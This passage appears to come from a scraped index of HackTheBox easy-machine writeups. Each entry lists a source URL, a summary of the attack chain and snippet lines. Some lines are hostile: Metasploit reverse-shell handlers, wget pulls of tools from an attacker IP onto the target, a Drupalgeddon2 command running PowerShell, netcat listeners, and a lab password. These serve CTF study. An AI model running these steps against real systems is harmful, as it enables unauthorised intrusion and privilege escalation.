- Techniques indexées : BloodHound shows Judith Mader has WriteOwner on Management group, chain ACL abuse to Management_SVC, GenericAll on CA_Operator, abuse ADCS ESC9 (no_security_extension) for DA

## 410 account suspended — Medium
- Source : `achines/easy/README.md` — https://medium.com/@azab3962/wingdata-htb-season10-12c3c0ce8dbf
- Techniques indexées : Null-byte username injection bypasses authentication and injects Lua payload into session file, recovery of XML-stored creds for lateral, sudo misconfig for root

## 410 account suspended — Medium
- Source : `achines/easy/README.md` — https://cyberkareem.medium.com/hackthebox-valentine-walkthrough-cb1d85c33a4e
- Techniques indexées : Exploit Heartbleed to leak SSH key passphrase from memory, tmux session hijack for root

## 410 account suspended — Medium
- Source : `achines/easy/README.md` — https://iritt.medium.com/exploiting-vulnerabilities-a-write-up-on-the-blue-machine-challenge-in-hack-the-box-3ceefbdc27a3

## 410 account suspended — Medium
- Source : `achines/easy/README.md` — https://olivierkonate.medium.com/hackthebox-boardlight-8ff0e907d7b2
- Techniques indexées : Exploit Dolibarr CVE-2023-30253 PHP injection for shell, find plaintext creds in config, exploit Enlightenment SUID CVE-2022-37706 for root

## 410 Deleted by author — Medium
- Source : `achines/easy/README.md` — https://itssunshinexd.medium.com/htb-machine-facts-writeup-en-9db1ec215330
- Techniques indexées : Register low-priv user, exploit IDOR in profile update to grant admin role, path traversal to read SSH key, sudo `facter --custom-dir` Ruby execution for root

## 410 Deleted by author — Medium
- Source : `achines/easy/README.md` — https://itssunshinexd.medium.com/htb-writeup-kobold-b20aa17eb3a0
- Techniques indexées : Send unauth POST to `/api/mcp/connect` injecting busybox reverse shell into child_process.spawn(), `newgrp docker` for container escape with bind-mounted host root

## 451 Not available — Medium
- Source : `achines/easy/README.md` — https://medium.com/@jamesjarviscyber/wifinetictwo-hackthebox-writeup-management-summary-654c16eb5647
- Techniques indexées : Login OpenPLC with default creds, upload PLC script for RCE, WPS Pixie Dust attack on WiFi, pivot to router for root

## [0xdf Cheatsheets](https://0xdf.gitlab.io/cheatsheets/offsec)
- Source : `achines/easy/README.md` — https://0xdf.gitlab.io/cheatsheets/offsec

## [hackthebox.com/machines](https://www.hackthebox.com/machines)
- Source : `achines/easy/README.md` — https://www.hackthebox.com/machines
  - `Ready. Set. PWN!`

## [NetSecFocus Trophy Room](https://docs.google.com/spreadsheets/d/1dwSMIAPIam0PuRBkCiDI88pU3yzrqqHkDtBngUHNCw8/)
- Source : `achines/easy/README.md` — https://docs.google.com/spreadsheets/d/1dwSMIAPIam0PuRBkCiDI88pU3yzrqqHkDtBngUHNCw8/
  - `Kyoto [Windows Buffer Overflow]`
  - `CVE-2023-6019`

## Active
- Source : `achines/easy/README.md` — https://0xrick.github.io/hack-the-box/active/
- Techniques indexées : Decrypt Group Policy Preferences password from SMB, Kerberoast Administrator SPN
  - `As Always we will start with nmap to scan for TCP ports and Services`
  - `nmap -sV -sT <IP>`
  - `smbclient //<IP>/Replication`
  - `smbclient //<IP>/Users -U SVC_TGS`
  - `Now if we return to our nmap scan.`
  - `And we got the ticket in john format so it’s ready for cracking.`
  - `We will use john to crack the ticket with rockyou.txt`
  - `jumbo version of john`

## Active
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/active-writeup-w-o-metasploit
- Techniques indexées : Decrypt Group Policy Preferences password from SMB, Kerberoast Administrator SPN
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap FAQ page`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `running services that weren’t identified by nmap. We’ll poke at these ports more if the other ports don’t pan out.`
  - `Similarly, we run an nmap scan with the`
  - `The nmap scan discloses the domain name of the machine to be active.htb. So we’ll edit the /etc/hosts file to map the machine’s IP address to the active.htb domain name.`

## Active
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-active-walkthrough/
- Techniques indexées : Decrypt Group Policy Preferences password from SMB, Kerberoast Administrator SPN
  - `Crack the hash (Hashcat)`
  - `I copied the hash value into a text file “hash.txt” for its decryption.`
  - `Then with the help of hashcat, we find out the hash mode and as result, it showed`
  - `hashcat -m 13100 hash.txt -a 0 /usr/share/wordlists/rockyou.txt --force --show`
  - `msf exploit(windows/smb/psexec) > exploit`
  - `Open ports and Running services (Nmap)`
  - `Access share file via Anonymous login (smbclient)`
  - `Psexec Exploit (Metasploit)`

## Active
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-active/
- Techniques indexées : Decrypt Group Policy Preferences password from SMB, Kerberoast Administrator SPN
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-07-28 20:19 EDT`
  - `root@violentunicorn:~/JohnTheRipper/run# ~/JohnTheRipper/run/john -w=/usr/share/wordlists/rockyou.txt hash.txt`
  - `root@violentunicorn:~/hackthebox# nmap -F <IP>`
  - `Nmap scan report for active.htb (<IP>)`
  - `Nmap done: 1 IP address (1 host up) scanned in 1.83 seconds`
  - `root@violentunicorn:~# smbclient -N -U "" //<IP>/Replication`
  - `/usr/bin/gpp-decrypt:21: warning: constant OpenSSL::Cipher::Cipher is deprecated`
  - `root@violentunicorn:~# smbclient -U svc_tgs //<IP>/Users`

## Active
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=jUc1J31DNdw
- Techniques indexées : Decrypt Group Policy Preferences password from SMB, Kerberoast Administrator SPN

## Alert
- Source : `achines/easy/README.md` — https://blog.bravosec.net/posts/HackTheBox-Writeup-Alert/
- Techniques indexées : XSS in markdown viewer to access internal page with arbitrary file read, crack password hash, overwrite cron-executed PHP file for root
  - `# Nmap 7.94SVN scan initiated Mon Dec 2 03:56:02 2024 as: /usr/lib/nmap/nmap -sVC --version-all -T4 -Pn -vv -oA ./nmap/full_tcp_scan -p 22,80, <IP>`
  - `directory-traversal`
  - `Nmap scan report`
  - `22/tcp open ssh syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.11`
  - `Read data files from: /usr/share/nmap`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/`
  - `# Nmap done at Mon Dec 2 03:56:16 2024 -- 1 IP address (1 host up) scanned in 13.82 seconds`
  - `gobuster vhost`

## Analytics
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=p1NsQSGeDv0
- Techniques indexées : Exploit Metabase CVE-2023-38646 pre-auth RCE for container shell, env variables reveal creds, OverlayFS CVE-2023-2640 for root on host

## Analytics | HackTheBox Walkthrough
- Source : `achines/easy/README.md` — https://gxbnt.medium.com/analytics-hackthebox-walkthrough-a9008b2e7a4e
- Techniques indexées : Exploit Metabase CVE-2023-38646 pre-auth RCE for container shell, env variables reveal creds, OverlayFS CVE-2023-2640 for root on host
  - `A payload for Metabase was searched for and used to exploit.`
  - `nmap -sV -sC -p- <IP>`
  - `Port 22 (SSH) and port 80 (HTTP) were found to be open.`
  - `python3 -m http.server 80`
  - `wget http://<VPN IP>/linpeas.sh`
  - `After analyzing the results of linpeas, the username and password were discovered, and they were employed to log in via SSH.`
  - `ssh metalytics@<machine_IP>`
  - `For the privilege escalation attempt, linpeas was downloaded onto the machine using a Python server, and the script was executed.`

## Antique
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=9f6LlROPJCo
- Techniques indexées : Extract printer password via SNMP OID walk, telnet access, CUPS (CVE-2012-5519) file read as root

## Arctic
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/arctic-writeup-w-o-metasploit
- Techniques indexées : Exploit ColdFusion directory traversal + RCE, kernel exploit for SYSTEM
  - `The exploit 45979 does not pan out. The directories listed in the exploit do not match the specific version of ColdFusion that is being used here. Arrexel did write an`
  - `The exploit tells us where the exploit file was saved.`
  - `Run the exploit in the same way and it uploads the exploit to the following directory on the target machine.`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on these ports.`
  - `: run default nmap scripts`
  - `nmap/initial`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`

## Arctic
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-arctic-walkthrough/
- Techniques indexées : Exploit ColdFusion directory traversal + RCE, kernel exploit for SYSTEM
  - `There are so many ways to transfer exploit to the target system, but we are using the Impacket tool to transfer exploit over smb. Let’s start smb server in the attacker machine.`
  - `Let’s crack the hash using an online hash-cracking tool called`
  - `payload, here we are using msfvenom to create our payload named`
  - `and turn on python server in the same directory where payload is stored.`
  - `Then, we need to upload our shell.jsp payload in the administrator console under scheduled feature.`
  - `. Let’s search for that exploit in GitHub. A simple search took us to the GitHub repository with exploit name:`
  - `Directory Traversal`
  - `Kernel Exploit MS10-059`

## Backdoor
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=2EjUMTGkb_w
- Techniques indexées : Exploit eBook Download plugin LFI, enumerate /proc to find gdbserver, exploit gdbserver for shell, SUID screen for root

## Bank
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-bank-walkthrough/
- Techniques indexées : Upload PHP reverse shell (bypass extension filter), find SUID binary for root
  - `So now I’m able to access the exact support.php page where I saw an upload option for uploading a PHP file hence we can try to upload a PHP backdoor instead of a genuine PHP file.`
  - `msf exploit(multi/handler) set payload php/meterpreter/reverse_tcp`
  - `msf exploit(multi/handler) exploit`
  - `so let’s initiate with nmap port enumeration.`
  - `nmap -A <IP>`
  - `Bypassing Authentication and File Upload Exploitation`
  - `msf use exploit/multi/handler`
  - `msf exploit(multi/handler) set lhost <IP>`

## Bank
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=JRPWFSzFaG0
- Techniques indexées : Upload PHP reverse shell (bypass extension filter), find SUID binary for root

## Bashed
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-bashed-walkthrough/
- Techniques indexées : Find phpbash webshell on dev server, pivot to scriptmanager, cron job runs Python as root
  - `We had used Python HTTP server for transferring file, you can also use an alternative method for transferring and download the malicious file from wget inside uploads directory.`
  - `msf exploit(multi/handler) set payload php/meterpreter/reverse_tcp`
  - `msf exploit(multi/handler) exploit`
  - `We have found machine architecture 14.0 in the above method. So we start looking for a related kernel exploit in Google and luckily found an exploit from`
  - `gcc poc.c -o pwn`
  - `At last, download complied file pwn into the target machine from wget inside`
  - `wget http://<IP>/pwn`
  - `chmod 777 pwn`

## Bashed
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/bashed-writeup-w-o-metasploit
- Techniques indexées : Find phpbash webshell on dev server, pivot to scriptmanager, cron job runs Python as root
  - `Since we get back a result, python is installed on the machine! Copy the python command from the list and change it to your attack machine’s ip address and listening port.`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap/initial`
  - `Before we start investigating port 80, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`
  - `Let’s do more enumeration on the web server. Run gobuster to enumerate directories.`

## Bashed
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=2DqdPcbYcy8
- Techniques indexées : Find phpbash webshell on dev server, pivot to scriptmanager, cron job runs Python as root

## Bastard
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/bastard-hackthebox-walkthrough/
- Techniques indexées : Exploit Drupal RCE for webshell, kernel exploit (MS15-051) for SYSTEM
  - `python drupalgeddon2.py -h http://bastard.htb -c 'powershell -nop -ep bypass .\m3.ps1'`
  - `Drupal 7.x – Drupalgeddon2 – RCE`
  - `As always, before we start our scan with nmap, we will put the`
  - `nmap --min-rate 5000 -p- -Pn -n -sS -T5 bastard.htb`
  - `execute remote code (RCE) without authentication`
  - `We will use the following exploit found in google:`
  - `python drupalgeddon2.py -h http://bastard.htb -c 'whoami'`
  - `We will raise in our kali a server with python (`

## Bastard
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=lP-E5vmZNC0
- Techniques indexées : Exploit Drupal RCE for webshell, kernel exploit (MS15-051) for SYSTEM

## Bastard
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/bastard-writeup-w-o-metasploit
- Techniques indexées : Exploit Drupal RCE for webshell, kernel exploit (MS15-051) for SYSTEM
  - `The gobuster, nikto and droopescan scans kept timing out. The web server seems to be not able to handle the requests that these tools were sending.`
  - `. It seems to be a deserialization vulnerability that leads to Remote Code Execution (RCE). Looking at the code, it we see that it visit the path`
  - `to conduct the exploit.`
  - `module. We’ll use this exploit to gain an initial foothold on the box.`
  - `Make the following changes to the exploit code.`
  - `Run the exploit.`
  - `Now the exploit should work.`
  - `file gives us a valid session cookie for the`

## Bastion
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-bastion-walkthrough/
- Techniques indexées : Access SMB backup share, mount VHD file, dump SAM hashes, crack mRemoteNG config for admin
  - `git clone https://github.com/haseebT/mRemoteNG-Decrypt.git`
  - `Open Port & Services (Nmap)`
  - `Since these labs are online, therefore they have static IP. The IP of Baiston is <IP> so let’s start with nmap port enumeration.`
  - `nmap -A <IP>`
  - `smbclient -L //<IP>`
  - `smbclient //<IP>/Backups`
  - `We cracked the hash online to find the password for the user L4mpje to be bureaulampje.`
  - `ssh l4mpje@<IP>`

## Bastion
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-bastion/
- Techniques indexées : Access SMB backup share, mount VHD file, dump SAM hashes, crack mRemoteNG config for admin
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-04-28 10:01 EDT`
  - `With John The Ripper I can crack the hash for user`
  - `# john --format=NT -w=/usr/share/wordlists/rockyou.txt hash.txt`
  - `# nmap -sC -sV -p- <IP>`
  - `Nmap scan report for bastion.htb (<IP>)`
  - `22/tcp open ssh OpenSSH for_Windows_7.9 (protocol 2.0)`
  - `Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows`
  - `Instead of transferring all the files with smbclient I’ll just mount the remote share:`

## Bastion
- Source : `achines/easy/README.md` — https://0xrick.github.io/hack-the-box/bastion/
- Techniques indexées : Access SMB backup share, mount VHD file, dump SAM hashes, crack mRemoteNG config for admin
  - `# Nmap 7.70 scan initiated Fri Sep 6 14:12:10 2019 as: nmap -sV -sT -sC -o nmapinitial bastion.htb`
  - `As always we will start with nmap to scan for open ports and services :`
  - `Nmap scan report for bastion.htb (<IP>)`
  - `22/tcp open ssh OpenSSH for_Windows_7.9 (protocol 2.0)`
  - `Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `# Nmap done at Fri Sep 6 14:14:02 2019 -- 1 IP address (1 host up) scanned in 112.22 seconds`
  - `root@kali:~/Desktop/HTB/boxes/bastion# smbclient --list //bastion.htb/ -U ""`

## Beep
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/beep-writeup-w-o-metasploit
- Techniques indexées : Multiple attack paths: LFI to read credentials, Shellshock, or RCE via FreePBX
  - `First, transfer the RCE exploit to the attack machine.`
  - `It runs but we don’t get a shell back. The nice thing about doing this with Burp is that we can see the request & response. In Burp go to`
  - `Oh boy, so many security misconfigurations! For this solution, let’s exploit the chmod command.`
  - `First, transfer the LFI exploit to the attack machine.`
  - `Looking at the exploit, it seems that the LFI vulnerability is in the`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`

## Beep
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=XJmBpOd__N8
- Techniques indexées : Multiple attack paths: LFI to read credentials, Shellshock, or RCE via FreePBX

## Beep
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-beep-walkthrough/
- Techniques indexées : Multiple attack paths: LFI to read credentials, Shellshock, or RCE via FreePBX
  - `msf exploit(multi/http/vtiger_soap_upload) exploit`
  - `Now we decided to use curl to exploit vulnerability`
  - `so let’s begin with nmap port enumeration.`
  - `nmap -sV <IP>`
  - `on google. Which came out to be a Metasploit’s Exploit.`
  - `We have used Metasploit exploit`
  - `use exploit/multi/http/vtiger_soap_upload`
  - `msf exploit(multi/http/vtiger_soap_upload) set rhost <IP>`

## Bizness Writeup — HackTheBox
- Source : `achines/easy/README.md` — https://medium.com/@kennethalvin596/bizness-writeup-hackthebox-0158c1ceeac2
- Techniques indexées : Exploit Apache OFBiz CVE-2023-49070 for shell, find hashed admin password in Derby DB, crack for root
  - `I found that we can do RCE to the machine, so let’s try to use the exploit from the CVE above`
  - `So first we do a quick scan on the machine with nmap`
  - `After seeing the login page, my first thoughts were about sql injection or brute force the credentials but after a few times i couldn’t reach to anything.`
  - `We see that it uses ApacheOFBIZ web framework. After some research what i found the CVE and bypass for the ApacheOFBIZ web framework`
  - `Now we see that we can execute any command by using the above exploit . So, we try to get reverse shell.`
  - `To crack it, I suggest using the following Python script that I found on this page:`

## Blocky
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=C2O-rilXA6I
- Techniques indexées : Decompile Minecraft plugin JAR to find DB creds, password reuse for SSH, sudo su for root

## Blocky
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-blocky-walkthrough/
- Techniques indexées : Decompile Minecraft plugin JAR to find DB creds, password reuse for SSH, sudo su for root
  - `Let’s begin with nmap port enumeration.`
  - `nmap -sV <IP>`
  - `ssh notch@<IP>`

## Blue
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-challenge-blue-walkthrough/
  - `so let’s begin with nmap port enumeration.`
  - `nmap -p- -A <IP> --open`
  - `When I extract the complete result of nmap I found the following details`
  - `From this result, I can conclude that the username is “haris”; moreover, the eternal blue vulnerability can exploit SMB 2.02.`
  - `Let confirm eternal blue vulnerability in the victim’s system using nmap script.`
  - `nmap --script vuln -p445 <IP>`
  - `Victim’s machine is vulnerable to eternal blue exploit.`
  - `use exploit/windows/smb/ms17_010_eternalblue`

## Blue
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/blue-writeup-w-o-metasploit
  - `Search for a non Metasploit exploit in the Exploit Database.`
  - `We’re working with Windows 7 so we’ll use exploit # 42315. Clone the exploit into the working directory.`
  - `Download mysmb.py since the exploit imports it. The download location is included in the exploit.`
  - `Make changes in the exploit to add the authentication credentials and the reverse shell payload.`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap/initial`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`

## Blue
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=YRsfX6DW10E

## Blunder
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-blunder/
- Techniques indexées : Generate wordlist from site via CeWL, bypass Bludit brute-force protection, upload PHP shell, CVE-2019-14287 sudo bypass for root
  - `However, because of CVE-2019-14287 in sudo, we can bypass the username check by using`
  - `snowscan@kali:~$ sudo nmap -sC -sV -F <IP>`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-30 15:29 EDT`
  - `Nmap scan report for blunder.htb (<IP>)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 37.68 seconds`
  - `snowscan@kali:~/htb/blunder$ curl -v http://blunder.htb`
  - `> User-Agent: curl/7.68.0`

## BoardLight
- Source : `achines/easy/README.md` — https://cyberarri.com/2024/12/31/boardlight-htb-writeup/
- Techniques indexées : Exploit Dolibarr CVE-2023-30253 PHP injection for shell, find plaintext creds in config, exploit Enlightenment SUID CVE-2022-37706 for root
  - `sudo nmap -Pn -p- <IP> -oN nmap.boardlight -T4 --min-rate=2000 -A`
  - `I checked how to use the exploit using the command “python exploit.py”.`
  - `python3 exploit.py http://crm.board.htb admin admin <LOCAL-IP> 4444`
  - `chmod +x exploit.sh`
  - `I ran the exploit using the command “./exploit.sh”.`
  - `A few things I enjoy are a good Burp, some Worms with Phishing, and good Cupps to enjoy with John and Hydra. Let’s be Social to Connect. Rock You!! 🙂`
  - `My first step was to perform an NMAP scan on the target machine using the given IP address. The scan I used was “`
  - `” to output to a file named “nmap.boardlight”, “`

## BoardLight
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=SM6OhymnMbg
- Techniques indexées : Exploit Dolibarr CVE-2023-30253 PHP injection for shell, find plaintext creds in config, exploit Enlightenment SUID CVE-2022-37706 for root

## Bounty
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/windows-boxes/bounty-writeup-w-o-metasploit
- Techniques indexées : Exploit IIS short filename disclosure, upload web.config with ASP code, JuicyPotato for SYSTEM
  - `It’s a file upload functionality. Let’s first try and upload a PNG file.`
  - `web.config bypass upload restrictions`
  - `There doesn’t seem to be anything useful. The gobuster scan reported two directories`
  - `Since this is the only port open, there has to be something on this web server that gives us initial access. Let’s run another gobuster scan with a larger wordlist.`
  - `directory that our original gobuster scan found.`
  - `This is good news! If we somehow can figure out a way to upload a file that contains ASPX code on the web server, we can execute the code by calling the file from the`
  - `extension, so we can upload a`
  - `Upload the file and view it.`

## Bounty
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-bounty-walkthrough/
- Techniques indexées : Exploit IIS short filename disclosure, upload web.config with ASP code, JuicyPotato for SYSTEM
  - `link for ASP webshell. So I copied the whole content of asp webshell on our web.config file and upload it.`
  - `msf exploit(multi/script/web_delivery) set payload windows/x64/meterpreter/reverse_tcp`
  - `Exploit Suggester truly proof itself by suggesting another exploit name to which target is vulnerable. So now we will go with the first option as highlighted in the image.`
  - `Open ports and Running services (Nmap)`
  - `Generate RCE by uploading web.config`
  - `Execute PowerShell one-liner in RCE (Metasploit)`
  - `Exploit kernel to get high privilege shell (Metasploit)`
  - `Let’s start off with our basic nmap command to find out the open ports and services.`

## Broker
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=Ul9WmUY49oM
- Techniques indexées : Exploit Apache ActiveMQ CVE-2023-46604 for shell, sudo nginx config to write root SSH key

## Busqueda
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=5dHgfviJWmg
- Techniques indexées : Exploit eval() code injection in Searchor Python library, find creds in .git config, relative PATH sudo abuse for root

## Cap
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=O_z6o2xuvlw
- Techniques indexées : IDOR vulnerability exposes PCAP with FTP creds, Python has cap_setuid capability for root

## Cap
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/cap-hackthebox-walkthrough/
- Techniques indexées : IDOR vulnerability exposes PCAP with FTP creds, Python has cap_setuid capability for root
  - `The scan result of NMAP shows that there are three important open ports i.e. Port 21 –FTP service having vsftpd 3.0.3 version, Port 22 –SSH version 8.2p1, and Port 80- HTTP service`
  - `The first thing always comes to mind is of doing Reconnaissance. Let’s start with the NMAP scan.`
  - `nmap -A <IP>`
  - `According to Nmap scan, we don’t have anonymous FTP login access. So, we will proceed to the webserver.`
  - `ssh nathan@<IP>`
  - `python –m SimpleHTTPServer 80`
  - `wget <IP> /linpeas.sh`
  - `chmod 777 linpeas.sh`

## CCTV
- Source : `achines/easy/README.md` — https://www.ibrahimisiaqbolaji.com/2026/03/cctv-hack-box-walkthrough.html
- Techniques indexées : Login `admin:admin` to ZoneMinder, exploit SQLi (CVE-2026-27470/CVE-2024-51482) to dump user hashes, pivot to localhost motionEye CVE for command injection as root

## CCTV HTB Writeup
- Source : `achines/easy/README.md` — https://medium.com/@ahmed.gamal113296/cctv-htb-writeup-7cedfa063f3e
- Techniques indexées : Login `admin:admin` to ZoneMinder, exploit SQLi (CVE-2026-27470/CVE-2024-51482) to dump user hashes, pivot to localhost motionEye CVE for command injection as root
  - `Sqlmap successfully detected that the **tid parameter was vulnerable to SQL injection**.`
  - `After confirming that the **tid parameter** was vulnerable to SQL injection, I began enumerating the database using **sqlmap**.`
  - `Next, I tried cracking the hash for the **mark** user using **hashcat** with the rockyou wordlist.`
  - `$ hashcat -m 3200 hash.txt rockyou.txt`
  - `After successfully cracking the password hash for the **mark** user, I attempted to authenticate to the system via **SSH** using the recovered credentials.`
  - `The password appeared to be stored as a **SHA1 hash**. I initially attempted to crack the hash offline using common wordlists, but none of the attempts were successful.`
  - `To verify that command injection was possible, I inserted the following payload inside the **Image File Name** field:`
  - `With command injection confirmed, I proceeded to obtain a reverse shell by injecting the following payload:`

## Certified
- Source : `achines/easy/README.md` — https://4xura.com/writeups-for-ctfs/htb-writeup-certificate/
- Techniques indexées : BloodHound shows Judith Mader has WriteOwner on Management group, chain ACL abuse to Management_SVC, GenericAll on CA_Operator, abuse ADCS ESC9 (no_security_extension) for DA
  - `Upload Bypass`
  - `running on Windows — this is uncommon and might indicate a custom or misconfigured web application worth investigating for RCE, LFI, or credential leaks.`
  - `Therefore, we will abuse ZIP file concatenation to bypass file upload filters, particularly against the target server which scans ZIPs for restricted file types like`
  - `Hash format identified via Hashcat:`
  - `The following 4 hash-modes match the structure of your input hash:`
  - `hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force`
  - `bloodhound-python`
  - `bloodhound-python -u 'lion.sk' -p '!QAZ2wsx' -d 'certificate.htb' -ns $target_ip --zip -c All -dc 'dc01.certificate.htb'`

## Chemistry
- Source : `achines/easy/README.md` — https://www.hackthebox.com/machines/chemistry
- Techniques indexées : Exploit pymatgen library for RCE, crack hash for SSH, AioHTTP path traversal for arbitrary file read as root
  - `Ready. Set. PWN!`

## Cicada — HackTheBox Writeup
- Source : `achines/easy/README.md` — https://medium.com/@chryb3r/cicada-hackthebox-writeup-44ce0910410b
- Techniques indexées : Enumerate AD users and shares, find plaintext password in file, password spray for valid creds, abuse SeBackupPrivilege for SYSTEM
  - `* Tools: Nmap, SMBClient, SMBMap, NetExec, Evil-WINRM, & Impacket`
  - `* Next, I used Impacket’s secretsdump tool to dump these user creds. Command: `impacket-secretsdump -sam sam -system system LOCAL``
  - `Nmap scan results`
  - `* Next, I added the domain to my /etc/hosts file with `sudo nano /etc/hosts``

## Code
- Source : `achines/easy/README.md` — https://4xura.com/ctf/htb-writeup-code/
- Techniques indexées : Bypass Python keyword filter by indexing `__subclasses__()` to reach `subprocess.Popen` for RCE, crack DB hash, abuse sudo Backy backup tool to read /root
  - `command injection, RCE, SSRF`
  - `RCE | Python Subclasses`
  - `# Python subclasses chain injection`
  - `Python Code Editor`
  - `Python Sandbox Escape`
  - `Path Traversal`
  - `22/tcp open ssh syn-ack OpenSSH 8.2p1 Ubuntu 4ubuntu0.12 (Ubuntu Linux; protocol 2.0)`
  - `Python WSGI HTTP server`

## Code | HacktheBox Writeup
- Source : `achines/easy/README.md` — https://medium.com/@CN-0x/code-hackthebox-writeup-7e73abc59aee
- Techniques indexées : Bypass Python keyword filter by indexing `__subclasses__()` to reach `subprocess.Popen` for RCE, crack DB hash, abuse sudo Backy backup tool to read /root
  - ``sudo nmap -sC -sV -p- --min-rate 10000 <IP> -Ao nmap-out``
  - `Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-13 17:32 EDT`
  - `> sudo nc -lvnp 9001`
  - `Alright, First I’ll check and see if Martin has any sudo privs using `sudo -l``
  - `As always, I start with my tried and true nmap scan`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.12 (Ubuntu Linux; protocol 2.0)`
  - `OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## CodePartTwo
- Source : `achines/easy/README.md` — https://threatninja.net/hack-the-box-codeparttwo-machine-walkthrough-easy-diffculty/
- Techniques indexées : Exploit vulnerable js2py version in Flask code editor for RCE, abuse npbackup-cli running as root for privesc
  - `# Nmap 7.94SVN scan initiated Fri Jan 30 11:55:34 2026 as: nmap -sC -sV -oA initial <IP>`
  - `Nmap Output:`
  - `└──╼ $nmap -sC -sV -oA initial <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `# Nmap done at Fri Jan 30 11:57:01 2026 -- 1 IP address (1 host up) scanned in 87.42 seconds`
  - `ssh-hostkey:`

## Codify
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=wH1Lp-sEVv4
- Techniques indexées : Exploit vm2 CVE-2023-32314 sandbox escape for RCE, find SQLite DB with bcrypt hash, exploit bcrypt comparison bug in bash for root

## Conversor Writeup (HackTheBox Easy Machine)
- Source : `achines/easy/README.md` — https://medium.com/@ivandano77/conversor-writeup-hackthebox-easy-machine-8826d24b8b0b
- Techniques indexées : XSLT injection to write malicious script executed by cron, CVE-2024-48990 needrestart PYTHONPATH hijack for root
  - `We can crack the hash offline with Hashcat or John, but we can also use online tools like CrackStation. Luckily, the password is weak and the hash can be cracked.`
  - `We start by discovering XSLT injection vulnerability in a web app. We write a shellcode via XSLT injection and get it executed via active cronjob.`
  - `Starting Nmap 7.95 ( https://nmap.org ) at 2025-12-17 15:07 CET`
  - `The Nmap scan showed 2 open ports. Port 22 for SSH and port 80 for Apache web server. Don’t forget to add “conversor.htb” to your “/etc/hosts” file.`
  - `## Discovering XSLT injection & exploitation attempts (RCE, file read)`
